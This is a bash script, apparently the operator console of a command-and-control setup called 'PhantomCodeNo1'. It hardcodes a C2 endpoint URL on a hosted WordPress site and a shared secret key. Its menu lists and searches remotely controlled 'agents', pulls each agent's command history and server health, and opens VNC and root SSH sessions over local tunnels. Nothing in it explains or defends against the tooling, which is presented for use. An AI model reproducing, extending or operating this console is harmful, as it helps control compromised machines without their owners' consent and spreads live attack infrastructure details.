#!/bin/bash
# ═══════════════════════════════════════════════════════════════
# 🔥 PHANTOM MASTER CONTROL - PhantomCodeNo1
# v4.0 - Dashboard, Search, History, Health, VNC/CLI
# ═══════════════════════════════════════════════════════════════

C2_SERVER="https://dev-panthon-code-no1.pantheonsite.io/wp-content/uploads/c2.php"
SECRET_KEY="PHANTOM_C2_KEY_2024"

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; BLUE='\033[0;34m'; CYAN='\033[0;36m'; NC='\033[0m'

banner() {
    clear
    echo -e "${CYAN}╔═══════════════════════════════════════════════════════════╗"
    echo -e "║         🔥 PHANTOM SECURITY LAB - MASTER CONTROL 🔥       ║"
    echo -e "╚═══════════════════════════════════════════════════════════╝${NC}"
}

# Fetch agents
fetch_agents() {
    curl -s "$C2_SERVER?key=$SECRET_KEY&action=list_agents"
}

# Dashboard
dashboard() {
    while true; do
        banner
        echo -e "${CYAN}  LIVE DASHBOARD${NC}"
        agents=$(fetch_agents)
        if [[ -z "$agents" || "$agents" == "[]" ]]; then
            echo -e "${YELLOW}  No agents registered${NC}"
        else
            echo -e "${CYAN}┌─────────────────────────────────────────────────────────────┐${NC}"
            echo -e "${CYAN}│ AGENT ID                    │ STATUS   │ OS      │ LAST SEEN${NC}"
            echo -e "${CYAN}├─────────────────────────────────────────────────────────────┤${NC}"
            echo "$agents" | jq -r '.[] | "\(.agent_id) | \(.status) | \(.os) | \(.last_seen)"' | while IFS='|' read -r id status os last; do
                if [[ "$status" == *"ONLINE"* ]]; then
                    echo -e "${GREEN}│ ● $id │ $status │ $os │ $last${NC}"
                else
                    echo -e "${RED}│ ○ $id │ $status │ $os │ $last${NC}"
                fi
            done
            echo -e "${CYAN}└─────────────────────────────────────────────────────────────┘${NC}"
        fi
        echo -e "${YELLOW}  Auto-refresh: 10s | Ctrl+C to exit${NC}"
        sleep 10
    done
}

# Search agents
search_agent() {
    read -p "Search term (hostname/os): " term
    agents=$(fetch_agents)
    echo "$agents" | jq -r --arg term "$term" '.[] | select(.hostname|contains($term) or .os|contains($term)) | "\(.agent_id) | \(.hostname) | \(.status)"'
}

# Command history
view_history() {
    read -p "Agent ID: " agent_id
    curl -s "$C2_SERVER?key=$SECRET_KEY&action=command_history&agent_id=$agent_id"
}

# Server health
server_health() {
    curl -s "$C2_SERVER?key=$SECRET_KEY&action=server_health"
}

# VNC connect
vnc_connect() {
    if ! command -v vncviewer &>/dev/null; then
        echo -e "${YELLOW}Installing tigervnc...${NC}"
        sudo pacman -S tigervnc --noconfirm
    fi
    vncviewer localhost:5900 &
}

# CLI connect
cli_connect() {
    ssh root@localhost -p 2222
}

# Main menu
while true; do
    banner
    echo "1. Live Dashboard"
    echo "2. Search Agent"
    echo "3. Command History"
    echo "4. Server Health"
    echo "5. VNC Connect"
    echo "6. CLI Connect"
    echo "7. Exit"
    read -p "Choice: " choice
    case $choice in
        1) dashboard ;;
        2) search_agent; read -p "Enter to continue..." ;;
        3) view_history; read -p "Enter to continue..." ;;
        4) server_health; read -p "Enter to continue..." ;;
        5) vnc_connect ;;
        6) cli_connect ;;
        7) exit 0 ;;
        *) echo "Invalid choice" ;;
    esac
done